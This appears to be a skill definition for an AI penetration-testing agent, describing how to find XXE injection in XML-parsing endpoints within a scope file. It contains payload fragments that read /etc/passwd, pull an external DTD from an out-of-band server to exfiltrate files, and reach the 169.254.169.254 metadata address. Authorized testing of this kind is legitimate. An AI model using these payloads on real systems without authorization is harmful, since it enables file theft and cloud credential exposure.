---
name: xxe
description: Find XXE (XML external entity) injection on in-scope endpoints that parse XML — uploads (SVG/XML/DOCX/XLSX), SOAP APIs, SAML, RSS/Atom imports, sitemap parsers — file read, SSRF, blind OOB via external DTD. Use when the task mentions "XXE", "external entity", "XML injection", "SAML", "SVG XXE".
---

# xxe

Any XML the server parses is a candidate: an external entity `<!ENTITY xxe SYSTEM "file:///etc/passwd">` makes the parser read the file (and often reflect it), or call out to your server (SSRF / blind-OOB via external DTD). Modern parsers disable external entities by default — the bug is a parser with them enabled (or parameter entities / XInclude for blind cases). Test every XML input point: file uploads (SVG, XML, DOCX/XLSX which are zipped XML), SOAP/SAML endpoints, import features, sitemap/robots fetchers. Read-only proof: file contents or an OOB callback; RCE via XXE (PHP/Java expectations) only if the policy allows.

## Scope guard

Load `scope.json` via `scope-guard`; in-scope hosts only, rate limits apply. Your OOB server (collaborator/interactsh) is fine. Read-only proof; no destructive DTDs.

## Run

1. Find XML sinks: upload endpoints (svg/xml/docx/xlsx), `/saml`, `/soap`, import/upload-parse endpoints from `app-map.json` + `discovered-paths.txt`; content-type `application/xml`, `text/xml`.
2. In-band test: upload/send XML with external entity referencing `file:///etc/passwd` (or `php://filter` for source) and reference `&xxe;` in a field — check response for file contents or error with content.
3. Blind/OOB: external DTD on your server (`<!ENTITY % dtd SYSTEM "http://oob/dtd"> %dtd;`) — callback proves parsing; then parameter-entity exfil of a file to your server.
4. SSRF variant: entity SYSTEM `http://169.254.169.254/...` (see ssrf-hunt for metadata rules).
5. XInclude / parameter entities for parsers that block classic entities.
6. Rank **Leads** (sink, parser, technique, proof, severity_hint) in report + JSON.

## Outputs

Under `outputs/vulns/<D>/`: `xxe-sinks.txt`, `xxe-leads.json` (`[{ "sink", "parser", "technique": "inband|oob|ssrf", "proof", "severity_hint" }]`), `xxe.md` (with Leads); append to `notes/`.

**Feeds**: confirmed leads → `04-reporting/triage-findings`. Details: `reference.md`; examples: `examples.md`.
